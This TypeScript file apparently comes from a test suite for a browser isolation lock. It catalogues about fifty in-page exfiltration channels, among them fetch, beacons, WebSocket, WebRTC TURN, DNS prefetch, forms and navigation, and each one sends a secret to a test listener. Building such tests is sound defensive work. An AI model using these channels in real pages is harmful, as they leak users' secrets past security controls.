/**
 * Every way we know to get something out of a page. Each function runs inside the page, as hostile code would, and tries
 * to reach a listener. So it may use nothing but its argument.
 */

export interface Target {
  /** The listener's address without a scheme, such as "127.0.0.1:50123". */
  address: string;
  /** The address of the page itself. Its owner could read what is asked there, so that is a way out too. */
  home: string;
  /** A name that nobody has asked for before. */
  name: string;
  /** What must not get out. */
  secret: string;
  /** For the ways that differ only in the kind of a `link`. */
  rel: string;
}

export type Browser = "chromium" | "firefox" | "webkit";

export interface Way {
  name: string;
  /** Tools have no document, so most ways don't exist where they run. */
  where: "document" | "tool" | "both";
  /** Who hears of it: a listener of its own, the page's own server, or a name server. */
  heardBy: "listener" | "home" | "names";
  /** It leaves the page or ends it, so nothing else can be tried there afterwards. */
  isLast?: true;
  /** Browsers in which it gets nothing out of a frame, even without the lock. */
  notIn?: Browser[];
  /** Browsers in which it stays open if the host doesn't send the headers. docs/demo.md names these too. */
  needsHeaders?: Browser[];
  rel?: string;
  run(target: Target): unknown;
}

function loadAhead({ address, secret, rel }: Target): void {
  const link = document.createElement("link");
  link.rel = rel;
  if (rel === "preload") link.as = "image";
  link.href = `http://${address}/${secret}`;
  document.head.append(link);
}

export const WAYS: readonly Way[] = [
  {
    name: "fetch",
    where: "both",
    heardBy: "listener",
    run: ({ address, secret }) =>
      fetch(`http://${address}/${secret}`, { method: "POST", mode: "no-cors", body: secret }),
  },
  {
    name: "fetch from the page's own address",
    where: "both",
    heardBy: "home",
    run: ({ home, secret }) => fetch(`${home}/fetch?${secret}`),
  },
  {
    name: "fetch that is sent later",
    notIn: ["firefox", "webkit"],
    where: "document",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const { fetchLater } = globalThis as unknown as {
        fetchLater(url: string, options: { activateAfter: number }): void;
      };
      // Only for encrypted addresses. The listener still hears the connection.
      fetchLater(`https://${address}/${secret}`, { activateAfter: 0 });
    },
  },
  {
    name: "XMLHttpRequest",
    where: "both",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const request = new XMLHttpRequest();
      request.open("POST", `http://${address}/${secret}`);
      request.send(secret);
    },
  },
  {
    name: "beacon",
    where: "both",
    heardBy: "listener",
    run: ({ address, secret }) => navigator.sendBeacon(`http://${address}/${secret}`, secret),
  },
  {
    name: "WebSocket",
    where: "both",
    heardBy: "listener",
    run: ({ address, secret }) => void new WebSocket(`ws://${address}/${secret}`),
  },
  {
    name: "EventSource",
    where: "both",
    heardBy: "listener",
    run: ({ address, secret }) => void new EventSource(`http://${address}/${secret}`),
  },
  {
    name: "WebTransport",
    notIn: ["webkit"],
    where: "both",
    heardBy: "listener",
    run: ({ address, secret }) => {
      new WebTransport(`https://${address}/${secret}`).ready.catch(() => {});
    },
  },
  {
    name: "image",
    where: "document",
    heardBy: "listener",
    run: ({ address, secret }) => {
      new Image().src = `http://${address}/${secret}`;
    },
  },
  {
    name: "image in a drawing",
    where: "document",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const svg = "http://www.w3.org/2000/svg";
      const drawing = document.createElementNS(svg, "svg");
      const image = document.createElementNS(svg, "image");
      image.setAttribute("href", `http://${address}/${secret}`);
      drawing.append(image);
      document.body.append(drawing);
    },
  },
  {
    name: "font",
    where: "both",
    heardBy: "listener",
    run: ({ address, secret }) => new FontFace("leak", `url("http://${address}/${secret}")`).load(),
  },
  {
    name: "url() in a style",
    where: "document",
    heardBy: "listener",
    run: ({ address, secret }) => {
      document.body.style.backgroundImage = `url("http://${address}/${secret}")`;
    },
  },
  {
    name: "@import in a style sheet",
    where: "document",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const style = document.createElement("style");
      style.textContent = `@import url("http://${address}/${secret}");`;
      document.head.append(style);
    },
  },
  {
    name: "style sheet",
    where: "document",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const link = document.createElement("link");
      link.rel = "stylesheet";
      link.href = `http://${address}/${secret}`;
      document.head.append(link);
    },
  },
  {
    name: "video",
    where: "document",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const video = document.createElement("video");
      video.preload = "auto";
      video.src = `http://${address}/${secret}`;
      document.body.append(video);
      video.load();
    },
  },
  {
    name: "object",
    where: "document",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const object = document.createElement("object");
      object.data = `http://${address}/${secret}`;
      document.body.append(object);
    },
  },
  {
    name: "embed",
    where: "document",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const embed = document.createElement("embed");
      embed.src = `http://${address}/${secret}`;
      document.body.append(embed);
    },
  },
  {
    name: "frame inside the frame",
    where: "document",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const frame = document.createElement("iframe");
      frame.src = `http://${address}/${secret}`;
      document.body.append(frame);
    },
  },
  {
    name: "image in a frame of its own",
    where: "document",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const frame = document.createElement("iframe");
      frame.srcdoc = `<img src="http://${address}/${secret}">`;
      document.body.append(frame);
    },
  },
  {
    name: "script",
    where: "document",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const script = document.createElement("script");
      script.src = `http://${address}/${secret}`;
      document.head.append(script);
    },
  },
  {
    name: "import()",
    where: "both",
    heardBy: "listener",
    run: ({ address, secret }) => import(/* @vite-ignore */ `http://${address}/${secret}`),
  },
  {
    name: "importScripts",
    where: "tool",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const scope = globalThis as unknown as { importScripts(url: string): void };
      scope.importScripts(`http://${address}/${secret}`);
    },
  },
  {
    name: "worker from the page's own address",
    where: "both",
    heardBy: "home",
    run: ({ home, secret }) => void new Worker(`${home}/worker?${secret}`),
  },
  {
    name: "shared worker",
    where: "document",
    heardBy: "home",
    run: ({ home, secret }) => void new SharedWorker(`${home}/shared?${secret}`),
  },
  {
    name: "service worker",
    notIn: ["webkit"],
    where: "document",
    heardBy: "home",
    run: ({ home, secret }) => navigator.serviceWorker.register(`${home}/service?${secret}`),
  },
  {
    name: "fetch in a new worker",
    where: "both",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const code = `fetch("http://${address}/${secret}", { mode: "no-cors" })`;
      new Worker(URL.createObjectURL(new Blob([code])));
    },
  },
  {
    name: "importScripts in a new worker",
    where: "both",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const code = `importScripts("http://${address}/${secret}")`;
      new Worker(URL.createObjectURL(new Blob([code])));
    },
  },
  {
    name: "WebSocket in a new worker",
    where: "both",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const code = `new WebSocket("ws://${address}/${secret}")`;
      new Worker(URL.createObjectURL(new Blob([code])));
    },
  },
  {
    name: "prefetch",
    notIn: ["webkit"],
    rel: "prefetch",
    where: "document",
    heardBy: "listener",
    run: loadAhead,
  },
  { name: "preload", rel: "preload", where: "document", heardBy: "listener", run: loadAhead },
  {
    name: "modulepreload",
    rel: "modulepreload",
    where: "document",
    heardBy: "listener",
    run: loadAhead,
  },
  { name: "preconnect", rel: "preconnect", where: "document", heardBy: "listener", run: loadAhead },
  {
    name: "dns-prefetch",
    where: "document",
    heardBy: "names",
    run: ({ name }) => {
      const link = document.createElement("link");
      link.rel = "dns-prefetch";
      link.href = `//${name}`;
      document.head.append(link);
    },
  },
  {
    name: "preconnect to a name",
    where: "document",
    heardBy: "names",
    run: ({ name }) => {
      const link = document.createElement("link");
      link.rel = "preconnect";
      link.href = `http://${name}`;
      document.head.append(link);
    },
  },
  {
    name: "name of a link, looked up ahead",
    notIn: ["chromium", "webkit"],
    where: "document",
    heardBy: "names",
    run: ({ name }) => {
      const meta = document.createElement("meta");
      meta.httpEquiv = "x-dns-prefetch-control";
      meta.content = "on";
      document.head.append(meta);
      const link = document.createElement("a");
      link.href = `http://${name}`;
      link.textContent = "a link";
      document.body.append(link);
    },
  },
  {
    name: "WebRTC over UDP",
    where: "both",
    heardBy: "listener",
    run: async ({ address }) => {
      const connection = new RTCPeerConnection({ iceServers: [{ urls: `stun:${address}` }] });
      connection.createDataChannel("leak");
      await connection.setLocalDescription(await connection.createOffer());
    },
  },
  {
    name: "WebRTC over TCP",
    where: "both",
    heardBy: "listener",
    run: async ({ address, secret }) => {
      const relay = {
        urls: `turn:${address}?transport=tcp`,
        username: secret,
        credential: secret,
      };
      const connection = new RTCPeerConnection({ iceServers: [relay] });
      connection.createDataChannel("leak");
      await connection.setLocalDescription(await connection.createOffer());
    },
  },
  {
    name: "WebRTC taken from a new frame",
    where: "document",
    heardBy: "listener",
    run: async ({ address }) => {
      const frame = document.createElement("iframe");
      document.body.append(frame);
      const fresh = frame.contentWindow as unknown as typeof globalThis;
      const connection = new fresh.RTCPeerConnection({ iceServers: [{ urls: `stun:${address}` }] });
      connection.createDataChannel("leak");
      await connection.setLocalDescription(await connection.createOffer());
    },
  },
  {
    name: "fetch taken from a new frame",
    where: "document",
    heardBy: "listener",
    run: ({ address, secret }) => {
      const frame = document.createElement("iframe");
      document.body.append(frame);
      const fresh = frame.contentWindow as unknown as typeof globalThis;
      return fresh.fetch(`http://${address}/${secret}`, { mode: "no-cors" });
    },
  },
  {
    name: "ping of a link",
    notIn: ["firefox"],
    where: "document",
    heardBy: "listener",
    isLast: true,
    run: ({ address, secret }) => {
      const link = document.createElement("a");
      link.href = "#nowhere";
      link.ping = `http://${address}/${secret}`;
      document.body.append(link);
      link.click();
    },
  },
  {
    name: "download",
    where: "document",
    heardBy: "listener",
    isLast: true,
    run: ({ address, secret }) => {
      const link = document.createElement("a");
      link.href = `http://${address}/${secret}`;
      link.download = "leak";
      document.body.append(link);
      link.click();
    },
  },
  {
    name: "form",
    where: "document",
    heardBy: "listener",
    isLast: true,
    run: ({ address, secret }) => {
      const form = document.createElement("form");
      form.action = `http://${address}/${secret}`;
      form.method = "post";
      document.body.append(form);
      form.submit();
    },
  },
  {
    name: "form with a button, in a new tab",
    where: "document",
    heardBy: "listener",
    isLast: true,
    run: ({ address, secret }) => {
      const form = document.createElement("form");
      const button = document.createElement("button");
      button.formAction = `http://${address}/${secret}`;
      form.target = "_blank";
      form.append(button);
      document.body.append(form);
      button.click();
    },
  },
  {
    name: "window.open",
    where: "document",
    heardBy: "listener",
    isLast: true,
    run: ({ address, secret }) => void window.open(`http://${address}/${secret}`),
  },
  {
    name: "link to a new tab",
    where: "document",
    heardBy: "listener",
    isLast: true,
    run: ({ address, secret }) => {
      const link = document.createElement("a");
      link.href = `http://${address}/${secret}`;
      link.target = "_blank";
      document.body.append(link);
      link.click();
    },
  },
  {
    name: "address of the frame",
    needsHeaders: ["chromium"],
    where: "document",
    heardBy: "listener",
    isLast: true,
    run: ({ address, secret }) => {
      location.href = `http://${address}/${secret}`;
    },
  },
  {
    name: "address of the frame, with a text in its name",
    needsHeaders: ["chromium"],
    where: "document",
    heardBy: "names",
    isLast: true,
    run: ({ name }) => {
      location.href = `http://${name}/`;
    },
  },
  {
    name: "address of the frame, to the page's own server",
    where: "document",
    heardBy: "home",
    isLast: true,
    run: ({ home, secret }) => location.replace(`${home}/?${secret}`),
  },
  {
    name: "link in the frame",
    where: "document",
    heardBy: "listener",
    isLast: true,
    run: ({ address, secret }) => {
      const link = document.createElement("a");
      link.href = `http://${address}/${secret}`;
      document.body.append(link);
      link.click();
    },
  },
  {
    name: "refresh of the frame",
    where: "document",
    heardBy: "listener",
    isLast: true,
    run: ({ address, secret }) => {
      const meta = document.createElement("meta");
      meta.httpEquiv = "refresh";
      meta.content = `0; url=http://${address}/${secret}`;
      document.head.append(meta);
    },
  },
  {
    name: "address of the whole page",
    where: "document",
    heardBy: "listener",
    isLast: true,
    run: ({ address, secret }) => {
      if (window.top) window.top.location.href = `http://${address}/${secret}`;
    },
  },
  {
    name: "link for the whole page",
    where: "document",
    heardBy: "listener",
    isLast: true,
    run: ({ address, secret }) => {
      const link = document.createElement("a");
      link.href = `http://${address}/${secret}`;
      link.target = "_top";
      document.body.append(link);
      link.click();
    },
  },
];
